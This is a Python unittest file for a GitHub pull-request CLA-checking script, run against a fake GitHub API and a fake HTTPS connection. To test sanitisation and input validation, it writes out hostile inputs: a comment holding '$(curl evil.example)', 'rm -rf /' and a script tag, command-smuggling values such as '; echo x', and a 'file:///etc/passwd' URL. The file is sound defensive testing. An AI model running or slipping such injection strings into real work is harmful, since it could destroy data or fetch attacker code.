"""Simulated cases for cla_check.py. No network, no token, no real account.

Run from the repository root:

    python -B -m unittest discover -v -s .github/scripts -p "test_*.py"
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import cla_check as cla  # noqa: E402

REPO = "FrankieBot/AirPilot-Windows-10-11"
OWNER = "FrankieBot"
HEAD = "a" * 40
BASE = "b" * 40


def user(login, kind="User"):
    return {"login": login, "type": kind}


def pull(author="ana", kind="User", state="open"):
    return {
        "number": 7,
        "state": state,
        "user": user(author, kind),
        "head": {"sha": HEAD},
        "base": {"sha": BASE, "ref": "main"},
    }


def commit(login="ana", kind="User"):
    return {"sha": "c" * 40, "author": user(login, kind) if login else None}


def comment(login, body, kind="User", number=1):
    return {
        "id": number,
        "user": user(login, kind),
        "body": body,
        "html_url": f"https://github.com/{REPO}/pull/7#issuecomment-{number}",
        "created_at": "2026-12-17T05:00:00Z",
        "updated_at": "2026-12-17T05:00:00Z",
    }


def bot(body, number=90):
    return comment(cla.BOT_LOGIN, body, kind="Bot", number=number)


class FakeGitHub:
    """Answers from memory and keeps what the script tried to post."""

    def __init__(self, pull_data, commits, comments, status=None):
        self.pull = pull_data
        self.commits = commits
        self.comments = list(comments)
        self.status = status
        self.posted = []

    def get(self, path):
        if path.startswith("pulls/"):
            return self.pull
        if path.endswith("/status"):
            statuses = []
            if self.status:
                statuses.append({"context": "CLA", "state": self.status[0], "description": self.status[1]})
            return {"statuses": statuses}
        raise AssertionError(f"unexpected read: {path}")

    def get_all(self, path):
        if path.endswith("/commits"):
            return self.commits
        if path.endswith("/comments"):
            return self.comments
        raise AssertionError(f"unexpected list: {path}")

    def post(self, path, payload):
        self.posted.append((path, payload))
        if path.endswith("/comments"):
            self.comments.append(bot(payload["body"], number=100 + len(self.posted)))
        if path.startswith("statuses/"):
            self.status = (payload["state"], payload["description"])
        return {}

    def bodies(self):
        return [payload["body"] for path, payload in self.posted if path.endswith("/comments")]

    def statuses(self):
        return [payload for path, payload in self.posted if path.startswith("statuses/")]


def run(fake):
    return cla.run(fake, REPO, 7, out=lambda _line: None)


class AcceptanceSentence(unittest.TestCase):
    def test_exact_sentence_is_accepted(self):
        self.assertTrue(cla.is_acceptance(cla.PHRASE))

    def test_case_spacing_and_final_period_do_not_matter(self):
        loose = (
            "  i have read the airpilot   license and the contributor license agreement\n"
            "and I agree to their terms  "
        )
        self.assertTrue(cla.is_acceptance(loose))

    def test_the_sentence_names_the_license_and_the_agreement(self):
        self.assertIn("license and the Contributor License Agreement", cla.PHRASE)
        self.assertIn("agree to their terms", cla.PHRASE)

    def test_the_earlier_sentence_without_the_license_is_not_enough(self):
        earlier = "I have read the AirPilot Contributor License Agreement and I agree to it."
        self.assertFalse(cla.is_acceptance(earlier))

    def test_the_workflow_filter_words_are_in_the_sentence(self):
        here = os.path.dirname(os.path.abspath(__file__))
        with open(os.path.join(here, "..", "workflows", "cla.yml"), encoding="utf-8") as handle:
            workflow = handle.read()
        needle = "contains(github.event.comment.body, '"
        self.assertEqual(workflow.count(needle), 1)
        words = workflow.split(needle, 1)[1].split("'", 1)[0]
        self.assertTrue(words)
        self.assertIn(words.casefold(), cla.PHRASE.casefold())

    def test_a_pasted_code_span_is_accepted(self):
        self.assertTrue(cla.is_acceptance(f"`{cla.PHRASE}`"))

    def test_extra_words_are_not_an_acceptance(self):
        self.assertFalse(cla.is_acceptance(cla.PHRASE + " But only for the tests."))
        self.assertFalse(cla.is_acceptance("I do not agree. " + cla.PHRASE))

    def test_a_quoted_sentence_is_not_an_acceptance(self):
        self.assertFalse(cla.is_acceptance("> " + cla.PHRASE))

    def test_empty_and_odd_values_are_not_an_acceptance(self):
        for value in ("", None, 5, [], {"body": cla.PHRASE}):
            self.assertFalse(cla.is_acceptance(value))


class WhoMustAccept(unittest.TestCase):
    def test_the_owner_with_agent_commits_needs_nothing(self):
        decision = cla.decide(pull(OWNER), [commit("claude")], [], OWNER)
        self.assertEqual(decision.required, ())
        self.assertEqual(decision.state, "success")
        self.assertIn("Not required", decision.description)

    def test_a_dependency_bot_needs_nothing(self):
        decision = cla.decide(pull("dependabot[bot]", "Bot"), [commit("dependabot[bot]", "Bot")], [], OWNER)
        self.assertEqual(decision.required, ())
        self.assertEqual(decision.state, "success")

    def test_an_outside_author_must_accept(self):
        decision = cla.decide(pull("ana"), [commit("ana")], [], OWNER)
        self.assertEqual(decision.required, ("ana",))
        self.assertEqual(decision.missing, ("ana",))
        self.assertEqual(decision.state, "pending")
        self.assertIn("1 contributor ", decision.description)

    def test_a_second_person_with_commits_must_accept_too(self):
        said = [comment("ana", cla.PHRASE)]
        decision = cla.decide(pull("ana"), [commit("ana"), commit("luis"), commit("luis")], said, OWNER)
        self.assertEqual(decision.required, ("ana", "luis"))
        self.assertEqual(decision.missing, ("luis",))
        self.assertEqual(decision.state, "pending")

    def test_owner_and_agent_commits_in_an_outside_pull_request_are_exempt(self):
        commits = [commit("ana"), commit(OWNER), commit("claude"), commit("copilot-swe-agent[bot]", "Bot")]
        decision = cla.decide(pull("ana"), commits, [], OWNER)
        self.assertEqual(decision.required, ("ana",))

    def test_commits_without_an_account_are_counted_and_do_not_block(self):
        said = [comment("ana", cla.PHRASE)]
        decision = cla.decide(pull("ana"), [commit("ana"), commit(None)], said, OWNER)
        self.assertEqual(decision.unlinked, 1)
        self.assertEqual(decision.state, "success")

    def test_account_names_compare_without_case(self):
        said = [comment("ANA", cla.PHRASE)]
        decision = cla.decide(pull("Ana"), [commit("ana")], said, "frankiebot")
        self.assertEqual(decision.required, ("Ana",))
        self.assertEqual(decision.state, "success")

    def test_someone_else_cannot_accept_for_the_author(self):
        said = [comment("mallory", cla.PHRASE), comment(OWNER, cla.PHRASE)]
        decision = cla.decide(pull("ana"), [commit("ana")], said, OWNER)
        self.assertEqual(decision.missing, ("ana",))

    def test_a_bot_comment_with_the_sentence_is_ignored(self):
        said = [comment("helper[bot]", cla.PHRASE, kind="Bot")]
        decision = cla.decide(pull("ana"), [commit("ana")], said, OWNER)
        self.assertEqual(decision.missing, ("ana",))

    def test_a_person_cannot_forge_the_record_marker(self):
        forged = cla.MARK_SIGNED.format(login="ana")
        said = [comment("ana", forged), comment("mallory", forged + "\n" + cla.MARK_ASK)]
        decision = cla.decide(pull("ana"), [commit("ana")], said, OWNER)
        self.assertEqual(decision.missing, ("ana",))
        self.assertFalse(decision.asked)

    def test_a_record_survives_a_deleted_comment(self):
        record = cla.record_body(REPO, pull("ana"), "ana", {"url": "u", "at": "t"})
        decision = cla.decide(pull("ana"), [commit("ana")], [bot(record)], OWNER)
        self.assertEqual(decision.state, "success")
        self.assertEqual(decision.to_record, ())

    def test_broken_api_shapes_do_not_raise(self):
        decision = cla.decide({"user": None}, [None, {}, {"author": "x"}], [None, {"user": None, "body": 3}], OWNER)
        self.assertEqual(decision.required, ())
        self.assertEqual(decision.unlinked, 3)


class WhatTheBotPosts(unittest.TestCase):
    def test_first_run_asks_once_and_marks_pending(self):
        fake = FakeGitHub(pull("ana"), [commit("ana")], [])
        run(fake)
        self.assertEqual(len(fake.bodies()), 1)
        ask = fake.bodies()[0]
        self.assertIn(cla.MARK_ASK, ask)
        self.assertIn(cla.PHRASE, ask)
        self.assertIn("@ana", ask)
        self.assertIn(f"/blob/{BASE}/CLA.md", ask)
        self.assertIn(f"/blob/{BASE}/LICENSE.md", ask)
        self.assertEqual(fake.statuses()[0]["state"], "pending")
        self.assertEqual(fake.statuses()[0]["context"], "CLA")

    def test_second_run_without_changes_posts_nothing(self):
        fake = FakeGitHub(pull("ana"), [commit("ana")], [])
        run(fake)
        before = len(fake.posted)
        run(fake)
        self.assertEqual(len(fake.posted), before)

    def test_the_sentence_turns_the_status_green_and_is_recorded_once(self):
        fake = FakeGitHub(pull("ana"), [commit("ana")], [])
        run(fake)
        fake.comments.append(comment("ana", cla.PHRASE, number=2))
        decision = run(fake)
        self.assertEqual(decision.state, "success")
        self.assertEqual(fake.status[0], "success")
        records = [body for body in fake.bodies() if cla.MARK_SIGNED.format(login="ana") in body]
        self.assertEqual(len(records), 1)
        self.assertIn("issuecomment-2", records[0])
        self.assertIn("2026-12-17T05:00:00Z", records[0])
        before = len(fake.posted)
        run(fake)
        self.assertEqual(len(fake.posted), before)

    def test_a_new_commit_gets_the_status_again(self):
        fake = FakeGitHub(pull("ana"), [commit("ana")], [comment("ana", cla.PHRASE)])
        run(fake)
        fake.pull = dict(fake.pull, head={"sha": "d" * 40})
        fake.status = None
        run(fake)
        self.assertEqual(len(fake.statuses()), 2)
        self.assertEqual(fake.statuses()[-1]["state"], "success")

    def test_the_owner_gets_a_green_status_and_no_comment(self):
        fake = FakeGitHub(pull(OWNER), [commit("claude")], [])
        run(fake)
        self.assertEqual(fake.bodies(), [])
        self.assertEqual(fake.status[0], "success")

    def test_a_closed_pull_request_is_not_asked(self):
        fake = FakeGitHub(pull("ana", state="closed"), [commit("ana")], [])
        run(fake)
        self.assertEqual(fake.bodies(), [])
        self.assertEqual(fake.status[0], "pending")

    def test_nothing_a_person_wrote_is_copied_into_the_bot_comments(self):
        hostile = "$(curl evil.example) `rm -rf /` <script>alert(1)</script> @everyone"
        said = [comment("ana", hostile, number=3), comment("ana", cla.PHRASE, number=4)]
        fake = FakeGitHub(pull("ana"), [commit("ana"), commit("luis")], said)
        run(fake)
        for body in fake.bodies():
            self.assertNotIn("evil.example", body)
            self.assertNotIn("<script>", body)
            self.assertNotIn("@everyone", body)

    def test_an_odd_head_commit_is_not_marked(self):
        fake = FakeGitHub(dict(pull("ana"), head={"sha": "not-a-sha; echo x"}), [commit("ana")], [])
        run(fake)
        self.assertEqual(fake.statuses(), [])


class FakeResponse:
    def __init__(self, status, body):
        self.status = status
        self._body = body

    def read(self):
        return self._body


class FakeConnection:
    """Stands in for http.client.HTTPSConnection. Nothing leaves the test."""

    made: list = []
    answers: list = []

    def __init__(self, host, port=None, timeout=None, context=None):
        self.host, self.port, self.timeout, self.context = host, port, timeout, context
        self.sent = None
        self.closed = False
        FakeConnection.made.append(self)

    def request(self, method, target, body=None, headers=None):
        self.sent = (method, target, body, dict(headers or {}))

    def getresponse(self):
        status, body = FakeConnection.answers.pop(0)
        return FakeResponse(status, body)

    def close(self):
        self.closed = True


class Client(unittest.TestCase):
    def setUp(self):
        self._real = cla.http.client.HTTPSConnection
        cla.http.client.HTTPSConnection = FakeConnection
        FakeConnection.made = []
        FakeConnection.answers = []

    def tearDown(self):
        cla.http.client.HTTPSConnection = self._real

    def test_a_call_goes_to_the_named_host_with_the_token_in_a_header_only(self):
        FakeConnection.answers = [(201, b'{"id": 1}')]
        client = cla.GitHub(REPO, "sk-test", "https://api.github.com")
        self.assertEqual(client.post("issues/7/comments", {"body": "hi"}), {"id": 1})
        connection = FakeConnection.made[0]
        method, target, body, headers = connection.sent
        self.assertEqual((connection.host, connection.port), ("api.github.com", None))
        self.assertEqual((method, target), ("POST", f"/repos/{REPO}/issues/7/comments"))
        self.assertEqual(json.loads(body), {"body": "hi"})
        self.assertEqual(headers["Authorization"], "Bearer sk-test")
        self.assertNotIn("sk-test", target)
        self.assertIsNotNone(connection.context)
        self.assertEqual(connection.timeout, 30)
        self.assertTrue(connection.closed)

    def test_an_enterprise_address_keeps_its_path(self):
        FakeConnection.answers = [(200, b"[]")]
        client = cla.GitHub(REPO, "sk-test", "https://ghe.example/api/v3/")
        self.assertEqual(client.get_all("pulls/7/commits"), [])
        _, target, body, _ = FakeConnection.made[0].sent
        self.assertEqual(target, f"/api/v3/repos/{REPO}/pulls/7/commits?per_page=100&page=1")
        self.assertIsNone(body)

    def test_a_refusal_or_a_redirect_is_an_error_and_is_not_followed(self):
        for status in (301, 403, 404, 500):
            FakeConnection.made = []
            FakeConnection.answers = [(status, b'{"message": "no"}')]
            client = cla.GitHub(REPO, "sk-test")
            with self.assertRaises(cla.ApiError) as caught:
                client.get("pulls/7")
            self.assertEqual(caught.exception.status, status)
            self.assertEqual(len(FakeConnection.made), 1)
            self.assertTrue(FakeConnection.made[0].closed)

    def test_main_reports_a_refusal_without_the_token(self):
        saved = dict(os.environ)
        try:
            os.environ.update(
                {"GITHUB_REPOSITORY": REPO, "GH_TOKEN": "sk-test", "PR_NUMBER": "7"}
            )
            os.environ.pop("GITHUB_API_URL", None)
            FakeConnection.answers = [(403, b'{"message": "Resource not accessible"}')]
            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                self.assertEqual(cla.main(), 1)
            self.assertIn("403", errors.getvalue())
            self.assertNotIn("sk-test", errors.getvalue())
        finally:
            os.environ.clear()
            os.environ.update(saved)

    def test_only_https_and_plain_repository_names(self):
        with self.assertRaises(ValueError):
            cla.GitHub(REPO, "t", "http://api.github.com")
        with self.assertRaises(ValueError):
            cla.GitHub(REPO, "t", "file:///etc/passwd")
        with self.assertRaises(ValueError):
            cla.GitHub(REPO, "t", "https://user@api.github.com")
        with self.assertRaises(ValueError):
            cla.GitHub("owner/repo/../../x", "t")
        with self.assertRaises(ValueError):
            cla.GitHub("owner repo", "t")

    def test_main_refuses_to_run_without_token_or_number(self):
        saved = dict(os.environ)
        try:
            os.environ.pop("GH_TOKEN", None)
            self.assertEqual(cla.main(), 2)
            os.environ["GH_TOKEN"] = "sk-test"
            os.environ["PR_NUMBER"] = "7; echo x"
            self.assertEqual(cla.main(), 2)
        finally:
            os.environ.clear()
            os.environ.update(saved)


if __name__ == "__main__":
    unittest.main()
